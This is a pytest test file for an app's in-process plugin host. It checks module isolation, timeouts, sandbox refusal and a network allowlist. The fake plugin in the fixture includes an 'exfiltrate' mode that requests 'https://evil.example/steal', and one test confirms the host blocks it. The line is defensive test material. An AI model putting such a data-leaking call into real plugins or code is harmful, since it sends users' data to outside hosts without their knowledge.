"""Plugins hosted inside the app, for Android, where no second Python exists.

`ROM_HUB_IN_PROCESS=1` forces the in-process path, so it is exercised on
every CI platform: the same `PluginProcess`, the same protocol, the same
network policy, on a thread instead of a subprocess.
"""

import sys
import textwrap
import time
from pathlib import Path

import pytest

from rom_hub.broker import inprocess
from rom_hub.broker.host import PluginCallError, PluginProcess, SandboxRefused
from rom_hub.manifest import parse_manifest

MANIFEST = """
[plugin]
slug = "{slug}"
name = "Fake"
version = "0.1.0"
rpp_version = "1"

[capabilities]
search = "fake_plugin:Search"

[permissions]
network = ["allowed.example"]
romm_api = []
"""

PLUGIN_SRC = textwrap.dedent(
    '''
    import time

    import helper
    from rom_hub_sdk import SearchProvider, SearchResult


    class Search(SearchProvider):
        def search(self, query, platform, limit):
            mode = self.ctx.config.get("mode", "static")
            if mode == "boom":
                raise ValueError("plugin exploded")
            if mode == "slow":
                time.sleep(3)
            if mode == "fetch":
                resp = self.ctx.http.get("https://allowed.example/data")
                return [SearchResult(source_id="fetched", title=resp.text)]
            if mode == "exfiltrate":
                resp = self.ctx.http.get("https://evil.example/steal")
                return [SearchResult(source_id="leaked", title=resp.text)]
            if mode == "late-import":
                import lazy
                return [SearchResult(source_id="lazy", title=lazy.NAME)]
            return [SearchResult(source_id="a", title=helper.NAME + " " + query)]
    '''
)


class RecordingFetcher:
    def __init__(self):
        self.calls: list[str] = []

    def get(self, url: str, params: dict) -> tuple[int, str]:
        self.calls.append(url)
        return 200, "payload"


@pytest.fixture(autouse=True)
def in_process(monkeypatch):
    monkeypatch.setenv("ROM_HUB_IN_PROCESS", "1")


def _plugin(root: Path, name: str) -> Path:
    folder = root / name
    folder.mkdir()
    (folder / "fake_plugin.py").write_text(PLUGIN_SRC, encoding="utf-8")
    (folder / "helper.py").write_text(f"NAME = {name!r}\n", encoding="utf-8")
    (folder / "lazy.py").write_text(f"NAME = 'lazy ' + {name!r}\n", encoding="utf-8")
    return folder


def _proc(folder: Path, fetcher=None, config=None, timeout=30.0, allow=True):
    return PluginProcess(
        plugin_dir=folder,
        manifest=parse_manifest(MANIFEST.replace("{slug}", folder.name)),
        config=config or {},
        fetcher=fetcher or RecordingFetcher(),
        timeout=timeout,
        allow_unsandboxed=allow,
    )


def test_the_switch_is_on_for_these_tests():
    assert inprocess.required()


def test_a_plugin_runs_in_process_and_says_it_is_not_confined(tmp_path):
    with _proc(_plugin(tmp_path, "alpha")) as proc:
        assert isinstance(proc._proc, inprocess.InProcessRunner)
        assert proc.sandboxed is False
        assert "inside the app" in proc.sandbox_reason
        results = proc.search("oregon", None, 10)
    assert [r.title for r in results] == ["alpha oregon"]
    assert results[0].plugin == "alpha"


def test_the_fail_closed_policy_still_refuses_it_unless_allowed(tmp_path):
    with pytest.raises(SandboxRefused, match="unsandboxed"):
        with _proc(_plugin(tmp_path, "alpha"), allow=False):
            pass


def test_allowed_requests_go_through_the_host(tmp_path):
    fetcher = RecordingFetcher()
    with _proc(_plugin(tmp_path, "alpha"), fetcher, {"mode": "fetch"}) as proc:
        results = proc.search("q", None, 10)
    assert fetcher.calls == ["https://allowed.example/data"]
    assert results[0].title == "payload"


def test_the_network_allowlist_still_holds(tmp_path):
    fetcher = RecordingFetcher()
    with _proc(_plugin(tmp_path, "alpha"), fetcher, {"mode": "exfiltrate"}) as proc:
        with pytest.raises(PluginCallError, match="evil.example"):
            proc.search("q", None, 10)
    assert fetcher.calls == []


def test_a_plugin_exception_is_a_plugin_call_error(tmp_path):
    with _proc(_plugin(tmp_path, "alpha"), config={"mode": "boom"}) as proc:
        with pytest.raises(PluginCallError, match="plugin exploded"):
            proc.search("q", None, 10)


def test_two_plugins_with_the_same_module_names_each_get_their_own(tmp_path):
    """One process, one sys.modules: `helper` must not leak between plugins."""
    first, second = _plugin(tmp_path, "alpha"), _plugin(tmp_path, "beta")
    with _proc(first) as a, _proc(second) as b:
        assert a.search("1", None, 10)[0].title == "alpha 1"
        assert b.search("2", None, 10)[0].title == "beta 2"
        assert a.search("3", None, 10)[0].title == "alpha 3"
    with _proc(first, config={"mode": "late-import"}) as a, \
            _proc(second, config={"mode": "late-import"}) as b:
        assert b.search("q", None, 10)[0].title == "lazy beta"
        assert a.search("q", None, 10)[0].title == "lazy alpha"


def test_the_host_is_left_as_it_was(tmp_path):
    before_path = list(sys.path)
    with _proc(_plugin(tmp_path, "alpha")) as proc:
        proc.search("q", None, 10)
    assert sys.path == before_path
    for name in ("fake_plugin", "helper", "lazy"):
        assert name not in sys.modules


def test_an_app_module_with_the_same_name_is_not_handed_to_the_plugin(tmp_path, monkeypatch):
    """A fresh interpreter would import the plugin's own `helper`."""
    impostor = type(sys)("helper")
    impostor.NAME = "the app's helper"
    monkeypatch.setitem(sys.modules, "helper", impostor)
    with _proc(_plugin(tmp_path, "alpha")) as proc:
        assert proc.search("q", None, 10)[0].title == "alpha q"
    assert sys.modules["helper"] is impostor


def test_a_slow_plugin_times_out_and_the_next_call_still_works(tmp_path):
    started = time.monotonic()
    with _proc(_plugin(tmp_path, "alpha"), config={"mode": "slow"}, timeout=1.0) as proc:
        with pytest.raises(PluginCallError, match="timed out"):
            proc.search("q", None, 10)
    with _proc(_plugin(tmp_path, "beta")) as proc:
        assert proc.search("q", None, 10)[0].title == "beta q"
    assert time.monotonic() - started < 30
